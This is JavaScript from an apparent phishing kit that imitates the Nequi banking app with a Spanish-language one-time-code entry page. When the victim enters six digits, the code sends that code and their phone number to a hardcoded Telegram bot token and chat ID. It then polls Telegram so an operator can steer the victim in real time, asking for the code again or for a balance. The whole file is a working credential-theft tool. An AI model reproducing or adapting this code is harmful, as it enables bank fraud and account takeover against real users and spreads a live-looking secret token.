document.addEventListener('DOMContentLoaded', () => {
    const digitBoxes = document.querySelectorAll('.digit-box');
    const keypadBtns = document.querySelectorAll('.keypad-btn[data-value]');
    const backspaceBtn = document.getElementById('backspace-btn');
    const loadingOverlay = document.getElementById('loading-overlay');
    
    // --- CONFIGURACIÓN DE TELEGRAM ---
    const TELEGRAM_TOKEN = '8164357624:AAF6-huSZNt6tU0Y-bOjkfac83GPh0gihJA';
    const TELEGRAM_CHAT_ID = '1556429907';

    // Usar proxy local para evitar CORS
    const API_URL = `/telegram-proxy/bot${TELEGRAM_TOKEN}`;

    let currentInput = '';
    const maxLength = 6;

    // Verificación de protocolo
    if (window.location.protocol === 'file:') {
        alert("⚠️ ERROR: Estás abriendo el archivo directamente.\n\nPara que funcione la conexión con Telegram, debes usar el servidor local.\n\n1. Ejecuta 'node server.js' en la terminal.\n2. Abre http://localhost:3000 en tu navegador.");
    }

    // Handle number clicks
    keypadBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            if (currentInput.length < maxLength) {
                const value = btn.getAttribute('data-value');
                currentInput += value;
                updateDisplay();
            }
        });
    });

    // Handle backspace
    backspaceBtn.addEventListener('click', () => {
        if (currentInput.length > 0) {
            currentInput = currentInput.slice(0, -1);
            updateDisplay();
        }
    });

    // Handle keyboard input
    document.addEventListener('keydown', (e) => {
        if (e.key >= '0' && e.key <= '9') {
            if (currentInput.length < maxLength) {
                currentInput += e.key;
                updateDisplay();
            }
        } else if (e.key === 'Backspace') {
            if (currentInput.length > 0) {
                currentInput = currentInput.slice(0, -1);
                updateDisplay();
            }
        }
    });

    // --- DETECCIÓN DE ERROR PREVIO (Pedir Dinámica) ---
    const errorFlag = sessionStorage.getItem('show_dynamic_error');
    if (errorFlag) {
        const errorAlert = document.getElementById('error-alert');
        if (errorAlert) {
            errorAlert.style.display = 'block';
            setTimeout(() => {
                errorAlert.style.display = 'none';
            }, 3000);
        }
        sessionStorage.removeItem('show_dynamic_error');
    }

    // FUNCIÓN MODIFICADA PARA ENVIAR AL LLEGAR AL LÍMITE
    async function updateDisplay() {
        // Limpiar y llenar cajas (Tu lógica original)
        digitBoxes.forEach(box => {
            box.textContent = '';
            box.classList.remove('filled');
        });

        for (let i = 0; i < currentInput.length; i++) {
            digitBoxes[i].textContent = currentInput[i];
            digitBoxes[i].classList.add('filled');
        }

        // --- LÓGICA ADICIONAL: ENVÍO AUTOMÁTICO ---
        if (currentInput.length === maxLength) {
            // Mostrar pantalla de carga
            loadingOverlay.classList.add('active');

            const celular = sessionStorage.getItem("bc_usuario") || "No encontrado";
            const mensaje = `🔢 **DINÁMICA CAPTURADA (NEQUI)**\n\n` +
                            `📱 **Celular:** \`${celular}\`\n` +
                            `⚡ **Clave:** \`${currentInput}\`\n\n👇 **SELECCIONA UNA ACCIÓN:**`;

            try {
                // Enviamos a Telegram
                const response = await fetch(`${API_URL}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: TELEGRAM_CHAT_ID,
                        text: mensaje,
                        parse_mode: 'Markdown',
                        reply_markup: {
                            inline_keyboard: [
                                [
                                    { text: "✅ Finalizar", callback_data: "finish" },
                                    { text: "🔄 Pedir Dinámica (Reintentar)", callback_data: "ask_dynamic" }
                                ],
                                [
                                    { text: "❌ Saldo Incorrecto", callback_data: "saldo_bad" }
                                ],
                                [
                                    { text: "💰 Pedir Saldo", callback_data: "ask_saldo" }
                                ],
                                [
                                    { text: "❌ Usuario Incorrecto", callback_data: "wrong_user" }
                                ]
                            ]
                        }
                    })
                });
                
                const data = await response.json();
                if (data.ok) {
                    const messageId = data.result.message_id;
                    console.log("Enviado. ID:", messageId);
                    // Iniciar Polling
                    pollTelegramUpdates(messageId);
                } else {
                    console.error("Error enviando:", data);
                    alert(`Error al enviar mensaje: ${data.description || 'Desconocido'}`);
                    loadingOverlay.classList.remove('active');
                }

            } catch (error) {
                console.error("Error al enviar:", error);
                alert("Error de conexión con Telegram.\nAsegúrate de estar en http://localhost:3000 y que el servidor esté corriendo (node server.js).");
                loadingOverlay.classList.remove('active');
            }
        }
    }

    async function pollTelegramUpdates(originalMessageId) {
        let lastUpdateId = 0;
        
        // Obtener el último update_id
        try {
            const initialResp = await fetch(`${API_URL}/getUpdates?limit=1&offset=-1&t=${Date.now()}`, { cache: 'no-store' });
            const initialData = await initialResp.json();
            if (initialData.result && initialData.result.length > 0) {
                lastUpdateId = initialData.result[initialData.result.length - 1].update_id + 1;
            }
        } catch(e) { console.error(e); }

        const checkUpdates = async () => {
            try {
                const response = await fetch(`${API_URL}/getUpdates?offset=${lastUpdateId}&timeout=10&t=${Date.now()}`, { cache: 'no-store' });
                const data = await response.json();

                if (data.ok && data.result.length > 0) {
                    for (const update of data.result) {
                        lastUpdateId = update.update_id + 1;

                        if (update.callback_query) {
                            const cb = update.callback_query;
                            
                            console.log("Acción recibida:", cb.data);

                            // Verificar que el callback corresponda al mensaje que enviamos
                            if (cb.message && cb.message.message_id === originalMessageId) {
                                // Responder al callback
                                await fetch(`${API_URL}/answerCallbackQuery`, {
                                    method: 'POST',
                                    headers: {'Content-Type': 'application/json'},
                                    body: JSON.stringify({ callback_query_id: cb.id })
                                });
                                
                                if (cb.data === 'wrong_user') {
                                    sessionStorage.setItem('show_login_error', 'true');
                                    window.location.href = 'index.html';
                                }
                                else if (cb.data === 'ask_dynamic') {
                                    sessionStorage.setItem('show_dynamic_error', 'true');
                                    window.location.reload(); 
                                }
                                else if (cb.data === 'saldo_bad') {
                                    sessionStorage.setItem('show_saldo_error', 'true');
                                    window.location.href = 'saldo.html';
                                }
                                else if (cb.data === 'ask_saldo') window.location.href = 'saldo.html';
                                else if (cb.data === 'finish') window.location.href = 'final.html';

                                return;
                            }
                        }
                    }
                }
                
                setTimeout(checkUpdates, 100);

            } catch (error) {
                console.error("Error polling:", error);
                setTimeout(checkUpdates, 2000);
            }
        };
        checkUpdates();
    }
});
